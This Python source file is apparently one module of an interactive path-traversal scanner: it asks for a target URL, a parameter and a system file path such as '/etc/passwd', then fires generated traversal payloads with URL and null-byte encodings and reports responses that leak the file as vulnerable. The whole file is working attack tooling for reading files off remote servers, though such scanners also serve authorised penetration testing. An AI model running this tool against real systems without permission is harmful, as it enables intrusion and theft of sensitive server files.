from __future__ import annotations

import sys

from .palette import C, color
from .session import http_get
from .uihelpers import err, info, ok, print_header, prompt, section, warn
from .encodings import ENCODINGS
from .urlmanip import get_keywords, inject_url, validate_url
from .paygen import generate_payloads

# ══════════════════════════════════════════════════════════════
# MODULE 2 — SINGLE PATH TEST
# ══════════════════════════════════════════════════════════════
def module_single_test() -> None:
    print_header("Single Path Test")
    print()

    target = prompt("Target URL")
    if not target:
        err("No URL.")
        return
    if not validate_url(target):
        err("Invalid URL. Must start with http:// or https://")
        return

    param_r = prompt("Parameter", "file")
    param   = param_r if param_r else "file"

    path = prompt("File path to test (e.g. /etc/passwd)")
    if not path:
        err("No path.")
        return

    trav_r   = prompt("Max traversal depth", "8")
    max_trav = int(trav_r) if trav_r.isdigit() else 8
    max_trav = max(0, min(max_trav, 20))

    print()
    print(color("  [*] Available encodings:", C.DIM))
    for k in ENCODINGS:
        print(f"    {color('»', C.DIM)} {color(k, C.CYAN)}")
    print()
    enc_r = prompt("Encodings (all / comma-separated)", "none,url,null_byte")
    if enc_r.lower() == "all":
        encodings = list(ENCODINGS.keys())
    elif enc_r:
        encodings = [e.strip() for e in enc_r.split(",") if e.strip() in ENCODINGS]
    else:
        encodings = ["none", "url", "null_byte"]

    timeout_r = prompt("Timeout (seconds)", "7")
    try:
        timeout = float(timeout_r) if timeout_r else 7.0
    except ValueError:
        timeout = 7.0

    proxy_r = prompt("Proxy URL (skip=blank)", "")
    proxies = proxy_r if proxy_r else None

    payloads  = generate_payloads(path, max_trav, encodings, wrappers=False)
    keywords  = get_keywords(path)
    section(f"Testing {len(payloads):,} payloads for {path}")
    print(f"    {color('Keywords:', C.CYAN)} {color(', '.join(keywords[:4]), C.DIM)}")
    print()

    found = 0
    for payload, enc_name, depth, orig_path in payloads:
        try:
            url = inject_url(target, param, payload)
        except ValueError as exc:
            err(str(exc))
            break
        try:
            status, size, body = http_get(url, timeout=timeout, proxies=proxies)
            matched = next((k for k in keywords if k.lower() in body.lower()), None)
            if matched:
                found += 1
                print(f"\n  {color('[VULN]', C.RED + C.BOLD)} "
                      f"{color(f'depth={depth} enc={enc_name}', C.WHITE)}")
                print(f"    {color('Payload  :', C.DIM)} {color(payload[:72], C.YELLOW)}")
                print(f"    {color('Keyword  :', C.DIM)} {color(matched, C.GREEN)}")
                print(f"    {color('Status   :', C.DIM)} "
                      f"{color(str(status), C.WHITE)}  "
                      f"Size: {color(f'{size:,}B', C.DIM)}")
            else:
                sys.stdout.write(
                    f"\r  {color('[~]', C.DIM)} "
                    f"depth={depth:<2} enc={enc_name:<18} "
                    f"status={status}  size={size:,}B   "
                )
                sys.stdout.flush()
        except KeyboardInterrupt:
            print()
            warn("Test interrupted.")
            break
        except Exception as exc:
            sys.stdout.write(
                f"\r  {color('[✘]', C.RED)} Error: {str(exc)[:50]}         "
            )
            sys.stdout.flush()

    print()
    if found == 0:
        info("No match found. Try more encodings, deeper traversal, or PHP wrappers.")
    else:
        ok(f"{found} vulnerable payload(s) found.")

